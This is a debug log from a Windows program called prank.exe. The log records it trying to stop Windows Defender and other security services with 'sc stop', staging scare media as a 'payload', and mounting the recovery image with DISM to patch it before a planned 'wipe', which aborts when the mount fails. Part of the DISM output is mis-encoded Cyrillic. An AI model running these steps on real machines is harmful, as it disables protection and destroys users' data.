[19:34:04] === prank start ===
[19:34:04] DBG sys.executable=C:\Users\User\DOWNLO~1\prank.3\python.exe
[19:34:04] DBG sys.argv[0]=C:\Users\User\DOWNLO~1\prank.3\prank.exe
[19:34:04] DBG module=C:\Users\User\Downloads\prank.3\prank.exe
[19:34:04] DBG real_exe=C:\Users\User\DOWNLO~1\prank.3\prank.exe
[19:34:04] admin ok
[19:34:06] run powershell rc=0
[19:34:06] run sc rc=5
[19:34:06] sc stop WinDefend failed rc=5 (protected)
[19:34:06] run sc rc=5
[19:34:06] sc stop WdNisSvc failed rc=5 (protected)
[19:34:06] run sc rc=1062
[19:34:06] sc stop Sense failed rc=1062 (protected)
[19:34:06] run sc rc=5
[19:34:06] sc stop SecurityHealthService failed rc=5 (protected)
[19:34:06] copied exe to payload: C:\Users\User\DOWNLO~1\prank.3\prank.exe
[19:34:06] copied assets: C:\Users\User\DOWNLO~1\prank.3\assets
[19:34:06] payload asset ok: scare.bmp
[19:34:06] payload asset ok: scream.wav
[19:34:06] payload ready: C:\Users\User\AppData\Local\Temp\prank_payload
[19:34:06] Winre found: C:\Windows\System32\Recovery\Winre.wim
[19:34:13] RUN: dism /Mount-Image /ImageFile:C:\Users\User\AppData\Local\Temp\winre_work\Winre.wim /Index:1 /MountDir:C:\Users\User\AppData\Local\Temp\winre_work\mount /ScratchDir:C:\Users\User\AppData\Local\Temp\winre_work\scratch
[19:34:15] RC=3242328359 OUT=
CЁбвҐ¬  DISM
‚ҐабЁп: 10.0.26100.9549


ЋиЁЎЄ : 0xc1420127

“Є § ­­л© ®Ўа § ў гЄ § ­­®¬ WIM-д ©«Ґ г¦Ґ Ї®¤Є«озҐ­ б ¤®бвгЇ®¬ ­ 
звҐ­ЁҐ Ё § ЇЁбм.

” ©« ¦га­ «  DISM ­ е®¤Ёвбп Ї®  ¤аҐбг C:\WINDOWS\Logs\DISM\dism.log
 ERR=
[19:34:15] mount failed
[19:34:15] winre patch = False
[19:34:15] ABORT: winre not patched, skip wipe
